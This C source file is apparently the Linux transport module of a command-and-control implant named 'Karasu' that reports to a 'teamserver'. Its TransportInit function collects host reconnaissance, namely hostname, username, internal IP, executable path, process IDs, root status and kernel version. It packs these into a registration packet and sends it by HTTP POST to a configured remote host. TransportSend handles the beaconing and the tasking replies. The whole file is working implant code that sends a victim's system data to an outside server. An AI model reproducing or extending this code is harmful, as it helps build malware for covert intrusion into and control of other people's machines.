#define _GNU_SOURCE
#include <Karasu.h>
#include <Transport.h>
#include <Package.h>
#include <Config.h>
#include <Parser.h>

#include <sys/socket.h>
#include <netdb.h>
#include <ifaddrs.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <pwd.h>
#include <sys/utsname.h>

BOOL TransportSend(PVOID Data, SIZE_T Size, PVOID* RecvData, PSIZE_T RecvSize) {
    int    sock      = -1;
    BYTE   chunk[4096];
    BYTE*  resp_buf  = NULL;
    SIZE_T resp_size = 0;
    SSIZE_T n;
    BOOL   success   = FALSE;
    char   port_str[8];
    char   hdr[640];
    int    hlen;
    struct addrinfo hints = {0}, *res = NULL;

    snprintf(port_str, sizeof(port_str), "%d", Instance.Config.Transport.Port);
    hints.ai_family   = AF_INET;
    hints.ai_socktype = SOCK_STREAM;

    if (getaddrinfo(Instance.Config.Transport.Host, port_str, &hints, &res) != 0) {
        printf("[-] getaddrinfo failed\n");
        goto leave;
    }

    sock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock < 0) {
        printf("[-] socket failed\n");
        goto leave;
    }

    if (connect(sock, res->ai_addr, (socklen_t)res->ai_addrlen) != 0) {
        printf("[-] connect failed\n");
        Instance.Session.Connected = FALSE;
        goto leave;
    }

    hlen = snprintf(hdr, sizeof(hdr),
        "POST /index.php HTTP/1.1\r\n"
        "Host: %s\r\n"
        "User-Agent: %s\r\n"
        "Content-Type: application/octet-stream\r\n"
        "Content-Length: %zu\r\n"
        "Connection: close\r\n"
        "\r\n",
        Instance.Config.Transport.Host,
        Instance.Config.Transport.UserAgent,
        Size);

    send(sock, hdr, (size_t)hlen, 0);
    send(sock, Data, Size, 0);

    while ((n = recv(sock, chunk, sizeof(chunk), 0)) > 0) {
        resp_buf  = realloc(resp_buf, resp_size + (size_t)n);
        memcpy(resp_buf + resp_size, chunk, (size_t)n);
        resp_size += (size_t)n;
    }

    success = TRUE;

    if (resp_buf && resp_size > 4 && RecvData && RecvSize) {
        for (SIZE_T i = 0; i + 3 < resp_size; i++) {
            if (resp_buf[i]   == '\r' && resp_buf[i+1] == '\n' &&
                resp_buf[i+2] == '\r' && resp_buf[i+3] == '\n') {
                SIZE_T off  = i + 4;
                SIZE_T bsz  = resp_size - off;
                if (bsz > 0) {
                    BYTE* body = malloc(bsz);
                    memcpy(body, resp_buf + off, bsz);
                    *RecvData = body;
                    *RecvSize = bsz;
                }
                break;
            }
        }
    }

leave:
    if (sock >= 0)  close(sock);
    if (res)        freeaddrinfo(res);
    if (resp_buf) { memset(resp_buf, 0, resp_size); free(resp_buf); }
    return success;
}

BOOL TransportInit(void) {
    PPACKAGE       pkg     = NULL;
    PVOID          resp    = NULL;
    SIZE_T         resp_sz = 0;
    BOOL           success = FALSE;

    /* system info */
    char hostname[256]     = {0};
    char ip[INET_ADDRSTRLEN] = "0.0.0.0";
    char proc_path[512]    = {0};
    int  os_major = 0, os_minor = 0, os_patch = 0;

    /* hostname */
    gethostname(hostname, sizeof(hostname) - 1);

    /* username */
    struct passwd* pw       = getpwuid(getuid());
    const char*    username = pw ? pw->pw_name : (getenv("USER") ? getenv("USER") : "unknown");

    /* first non-loopback IPv4 */
    struct ifaddrs *ifaddr = NULL, *ifa = NULL;
    getifaddrs(&ifaddr);
    for (ifa = ifaddr; ifa; ifa = ifa->ifa_next) {
        if (!ifa->ifa_addr || ifa->ifa_addr->sa_family != AF_INET) continue;
        if (strcmp(ifa->ifa_name, "lo") == 0) continue;
        struct sockaddr_in* sin = (struct sockaddr_in*)ifa->ifa_addr;
        inet_ntop(AF_INET, &sin->sin_addr, ip, sizeof(ip));
        break;
    }
    if (ifaddr) freeifaddrs(ifaddr);

    /* process path via /proc/self/exe */
    SSIZE_T plen = readlink("/proc/self/exe", proc_path, sizeof(proc_path) - 1);
    if (plen > 0) proc_path[plen] = '\0';
    else          snprintf(proc_path, sizeof(proc_path), "unknown");

    /* OS version from uname */
    struct utsname uts = {0};
    uname(&uts);
    sscanf(uts.release, "%d.%d.%d", &os_major, &os_minor, &os_patch);

    /* build register packet */
    pkg = PackageCreate(COMMAND_REGISTER);

    PackageAddInt32(pkg, Instance.Session.AgentID);              /* 1  AgentID    */
    PackageAddBytes(pkg, (BYTE*)hostname, strlen(hostname));     /* 2  Hostname   */
    PackageAddBytes(pkg, (BYTE*)username, strlen(username));     /* 3  Username   */
    PackageAddBytes(pkg, (BYTE*)"", 0);                          /* 4  Domain     */
    PackageAddBytes(pkg, (BYTE*)ip, strlen(ip));                 /* 5  InternalIP */
    PackageAddBytes(pkg, (BYTE*)proc_path, strlen(proc_path));   /* 6  ProcPath   */
    PackageAddInt32(pkg, (UINT32)getpid());                      /* 7  PID        */
    PackageAddInt32(pkg, (UINT32)getppid());                     /* 8  ParentPID  */
    PackageAddInt32(pkg, 2);                                     /* 9  Arch x64   */
    PackageAddInt32(pkg, getuid() == 0 ? 1 : 0);                /* 10 Elevated   */
    PackageAddInt32(pkg, (UINT32)os_major);                      /* 11 OS major   */
    PackageAddInt32(pkg, (UINT32)os_minor);                      /* 12 OS minor   */
    PackageAddInt32(pkg, (UINT32)os_patch);                      /* 13 OS patch   */
    PackageAddInt32(pkg, 0);                                     /* 14 OS sp      */
    PackageAddInt32(pkg, 0);                                     /* 15 OS build   */
    PackageAddInt32(pkg, 9);                                     /* 16 OS arch x64*/
    PackageAddInt32(pkg, (UINT32)Instance.Config.Sleeping);      /* 17 Sleep      */

    if (PackageTransmit(pkg, &resp, &resp_sz)) {
        printf("[+] register packet sent\n");
        if (resp && resp_sz >= 4) {
            UINT32 confirmed_id = 0;
            memcpy(&confirmed_id, resp, 4); /* teamserver replies with AgentID LE */
            printf("[+] confirmed_id => %08x  agent_id => %08x\n",
                   confirmed_id, Instance.Session.AgentID);
            if (confirmed_id == Instance.Session.AgentID) {
                printf("[+] connected!\n");
                Instance.Session.Connected = TRUE;
                success = TRUE;
            }
        }
        if (resp) { free(resp); resp = NULL; }
    } else {
        printf("[-] register transmit failed\n");
    }

    return success;
}
